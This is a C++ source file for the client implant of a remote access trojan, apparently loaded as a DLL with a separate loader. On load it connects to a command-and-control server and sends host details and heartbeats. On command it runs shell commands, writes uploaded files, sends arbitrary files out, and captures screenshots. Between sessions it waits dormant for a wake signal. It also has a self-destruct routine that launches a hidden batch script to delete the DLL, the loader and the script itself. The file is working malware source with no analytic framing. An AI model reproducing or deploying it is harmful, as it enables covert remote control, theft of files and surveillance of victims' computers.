#include "pch.h"
#include "MyClient.h"
#include "../Common/Command.h"
#include "Utility.h"
#include <cstdio>

// Server address: use domain name for production, IP for local testing.
// In production, point this domain to your server via DNS A record.
// Example: "c2.yourdomain.com" or "127.0.0.1" for local dev.
#define SERVER_HOST    "127.0.0.1"
#define PORT           65533
#define WAKE_PORT      65534
#define HEARTBEAT_TIME 30000
#define RECONNECT_TIME 3000

static CRITICAL_SECTION critSec;
static HANDLE hHBThread = NULL;
static HMODULE g_hModule = NULL;  // DLL module handle for self-delete

// Self-destruct: create a bat script that waits for process exit,
// then deletes DLL, Loader exe, and itself.
static void SelfDestruct() {
    // Get DLL path
    wchar_t dllPath[MAX_PATH] = {};
    GetModuleFileNameW(g_hModule, dllPath, MAX_PATH);

    // Get Loader exe path
    wchar_t exePath[MAX_PATH] = {};
    GetModuleFileNameW(NULL, exePath, MAX_PATH);

    // Build bat path in temp dir
    wchar_t tempDir[MAX_PATH] = {};
    GetTempPathW(MAX_PATH, tempDir);
    wchar_t batPath[MAX_PATH] = {};
    swprintf(batPath, MAX_PATH, L"%s_cleanup_%lu.bat", tempDir, GetCurrentProcessId());

    // Write bat: wait for process to die, then delete everything
    FILE* f = _wfopen(batPath, L"w");
    if (f) {
        fprintf(f, "@echo off\n");
        fprintf(f, ":wait\n");
        fprintf(f, "tasklist /FI \"PID eq %lu\" 2>nul | find \"%lu\" >nul\n",
            GetCurrentProcessId(), GetCurrentProcessId());
        fprintf(f, "if not errorlevel 1 (\n");
        fprintf(f, "    timeout /t 1 /nobreak >nul\n");
        fprintf(f, "    goto wait\n");
        fprintf(f, ")\n");
        fwprintf(f, L"del /f /q \"%s\"\n", dllPath);
        fwprintf(f, L"del /f /q \"%s\"\n", exePath);
        // Delete bat itself
        fwprintf(f, L"del /f /q \"%s\"\n", batPath);
        fclose(f);

        // Launch bat hidden
        STARTUPINFOW si = { sizeof(si) };
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;
        PROCESS_INFORMATION pi = {};
        wchar_t cmdLine[MAX_PATH + 32];
        swprintf(cmdLine, MAX_PATH + 32, L"cmd.exe /c \"%s\"", batPath);
        CreateProcessW(NULL, cmdLine, NULL, NULL, FALSE,
            CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }

    // Terminate self
    TerminateProcess(GetCurrentProcess(), 0);
}

static DWORD WINAPI HeartBeatThread(LPVOID p) {
    MySocket* s = ((MySocket*)p)->New();
    while (true) {
        if (!s->SendHeartBeat()) { s->FreeCopy(); delete s; return 1; }
        Sleep(HEARTBEAT_TIME);
    }
}

// Block until server sends a wake signal to WAKE_PORT.
// Returns true if woken successfully, false on error.
static bool WaitForWake() {
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);

    SOCKET listenSock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (listenSock == INVALID_SOCKET) return false;

    int opt = 1;
    setsockopt(listenSock, SOL_SOCKET, SO_REUSEADDR, (const char*)&opt, sizeof(opt));

    sockaddr_in addr = {};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(WAKE_PORT);
    addr.sin_addr.S_un.S_addr = INADDR_ANY;

    if (bind(listenSock, (sockaddr*)&addr, sizeof(addr)) == SOCKET_ERROR) {
        closesocket(listenSock);
        return false;
    }
    if (listen(listenSock, 1) == SOCKET_ERROR) {
        closesocket(listenSock);
        return false;
    }

    // Block here: client is dormant, waiting for server to connect
    SOCKET conn = accept(listenSock, NULL, NULL);
    closesocket(listenSock);
    if (conn == INVALID_SOCKET) return false;

    // Receive wake magic
    UINT32 netMagic = 0;
    int ret = recv(conn, (char*)&netMagic, 4, 0);
    closesocket(conn);

    return (ret == 4 && ntohl(netMagic) == PACKET_MAGIC);
}

static DWORD WINAPI MainThread(LPVOID p) {
    MySocket* s = (MySocket*)p;
    bool firstRun = true;

    while (true) {
        // --- 阶段 1: 首次直接连接；之后进入假死，等 server 唤醒 ---
        if (firstRun) {
            firstRun = false;
        } else {
            // 假死状态：监听 WAKE_PORT，阻塞等待 server 唤醒信号
            if (!WaitForWake()) {
                Sleep(RECONNECT_TIME);
                continue;
            }
            // 被唤醒，重新初始化 socket
            if (!s->SocketInit(critSec)) return 1;
        }

        // --- 阶段 2: 连接 server ---
        while (!s->Connect(SERVER_HOST, PORT)) Sleep(RECONNECT_TIME);

        // --- 阶段 3: 握手，发送本机信息 ---
        PCMsg* msg = s->GetPCMsg();
        if (!msg || !s->SendMsg(msg)) {
            delete msg;
            s->Free();
            if (!s->SocketInit(critSec)) return 1;
            Sleep(RECONNECT_TIME);
            continue;
        }
        delete msg;

        // --- 阶段 4: 启动心跳线程 ---
        hHBThread = CreateThread(NULL, 0, HeartBeatThread, s, 0, NULL);
        if (!hHBThread) {
            s->Free();
            if (!s->SocketInit(critSec)) return 1;
            Sleep(RECONNECT_TIME);
            continue;
        }
        Sleep(500);

        // --- 阶段 4: 命令循环（被控状态） ---
        UINT32 cmd = 0;
        bool session = true;
        while (session) {
            if (!s->RecvUint32(&cmd)) break;  // 网络断开 → 跳出

            switch (cmd) {
            case HELP: break;

            case CMD: {
                wchar_t* inst = nullptr;
                if (!s->RecvString(&inst)) { session = false; break; }

                wchar_t* result = new wchar_t[CMDSIZE];
                ZeroMemory(result, CMDSIZE * sizeof(wchar_t));

                if (!PipeCmd(inst, result, true)) {
                    wchar_t errBuf[512];
                    swprintf(errBuf, 512, L"Command execution failed: %s", inst);
                    s->SendStatus(false, errBuf);
                    delete[] inst; delete[] result;
                    break;
                }

                s->SendStatus(true);
                s->SendString(result);
                delete[] inst; delete[] result;
                break;
            }

            case UPLOAD: {
                wchar_t* path = nullptr;
                if (!s->RecvString(&path)) { session = false; break; }

                wchar_t err[512] = {};
                if (s->RecvFileToDisk(path, err, 512)) {
                    s->SendStatus(true);
                }
                else {
                    wchar_t emsg[1024];
                    swprintf(emsg, 1024, L"Upload write failed for '%s': %s", path, err);
                    s->SendStatus(false, emsg);
                }
                delete[] path;
                break;
            }

            case DOWNLOAD: {
                wchar_t* path = nullptr;
                if (!s->RecvString(&path)) { session = false; break; }

                {
                    HANDLE hFile = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL | FILE_FLAG_SEQUENTIAL_SCAN, NULL);
                    if (hFile == INVALID_HANDLE_VALUE) {
                        wchar_t emsg[512];
                        swprintf(emsg, 512, L"File not found or access denied (error=%lu): %s", GetLastError(), path);
                        s->SendStatus(false, emsg);
                        delete[] path; break;
                    }
                    DWORD fileSize = GetFileSize(hFile, NULL);
                    if (fileSize == INVALID_FILE_SIZE || fileSize > MAX_PACKET_SIZE) {
                        wchar_t emsg[512];
                        swprintf(emsg, 512, L"File too large (size=%lu): %s", fileSize, path);
                        CloseHandle(hFile);
                        s->SendStatus(false, emsg);
                        delete[] path; break;
                    }
                    char* buf = new char[fileSize];
                    DWORD bytesRead;
                    if (!ReadFile(hFile, buf, fileSize, &bytesRead, NULL)) {
                        wchar_t emsg[512];
                        swprintf(emsg, 512, L"ReadFile failed (error=%lu): %s", GetLastError(), path);
                        CloseHandle(hFile); delete[] buf;
                        s->SendStatus(false, emsg);
                        delete[] path; break;
                    }
                    CloseHandle(hFile);

                    s->SendStatus(true);
                    s->SendPacket(buf, bytesRead);
                    delete[] buf;
                }
                delete[] path;
                break;
            }

            case SCREENSHOT: {
                s->CaptureAndSendScreenshot();
                break;
            }

            case SUICIDE:
                session = false;
                break;

            case KILL:
                // Clean up before self-destruct
                if (hHBThread) { TerminateThread(hHBThread, 0); CloseHandle(hHBThread); hHBThread = NULL; }
                s->Free();
                SelfDestruct();  // does not return
                break;
            }
        }

        // --- 阶段 6: 断连清理，进入假死状态 ---
        if (hHBThread) { TerminateThread(hHBThread, 0); CloseHandle(hHBThread); hHBThread = NULL; }
        s->Free();
        // 回到 while(true) 顶部 → WaitForWake() 阻塞等待 server 唤醒
    }

    return 0;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID) {
    if (reason == DLL_PROCESS_ATTACH) {
        g_hModule = hModule;
        InitializeCriticalSection(&critSec);
        MySocket* c = new MySocket;
        if (!c->SocketInit(critSec)) { delete c; return FALSE; }
        CreateThread(NULL, 0, MainThread, c, 0, NULL);
    }
    return TRUE;
}
